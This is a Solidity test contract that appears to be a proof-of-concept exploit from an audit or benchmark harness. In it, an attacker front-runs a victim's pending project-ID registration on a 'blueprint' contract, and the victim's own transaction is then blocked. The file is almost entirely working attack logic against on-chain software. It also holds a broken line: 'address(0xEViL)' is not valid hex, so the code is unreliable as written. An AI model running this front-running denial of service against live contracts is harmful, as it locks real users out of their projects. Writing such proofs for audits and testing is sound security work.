// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L09_r1 is ExhibitHarness {
    function _victimCreate(bytes32 pid) internal returns (bool ok) {
        vm.startPrank(address(0xBEEF));
        (ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndProposalRequest.selector,
                pid,
                "cmVjUGFyYW0=",
                "https://server.example.com"
            )
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xEViL);
        _attacker(attacker);
        address victim = address(0xBEEF);
        _victim(victim);

        // Probe 1: victim creates a project with a fresh projectId - must succeed
        bytes32 pid1 = keccak256("victim project 1");
        _probe("victimCreateProject", address(blueprint), abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector,
            pid1, "cmVjUGFyYW0=", "https://server.example.com"
        ));
        bool okBefore = _victimCreate(pid1);
        assertTrue(okBefore, "probe before failed");

        // Attack: attacker front-runs the victim's next pending projectId
        bytes32 pid2 = keccak256("victim project 2"); // extracted from victim's pending tx
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(
            pid2, "YXR0YWNrZXIgcGFyYW0=", "https://attacker.example.com"
        );

        // Probe 2: victim's fresh project creation with pid2 now reverts (DoS)
        _probe("victimCreateProject", address(blueprint), abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector,
            pid2, "cmVjUGFyYW0=", "https://server.example.com"
        ));
        bool okAfter = _victimCreate(pid2);
        assertFalse(okAfter, "victim create should be blocked by front-run");

        // Check overwrite hypothesis: re-registering an existing projectId must revert
        vm.prank(attacker);
        vm.expectRevert();
        blueprint.createProjectIDAndProposalRequest(
            pid1, "c3RlYWwgcGFyYW0=", "https://attacker.example.com"
        );
    }
}
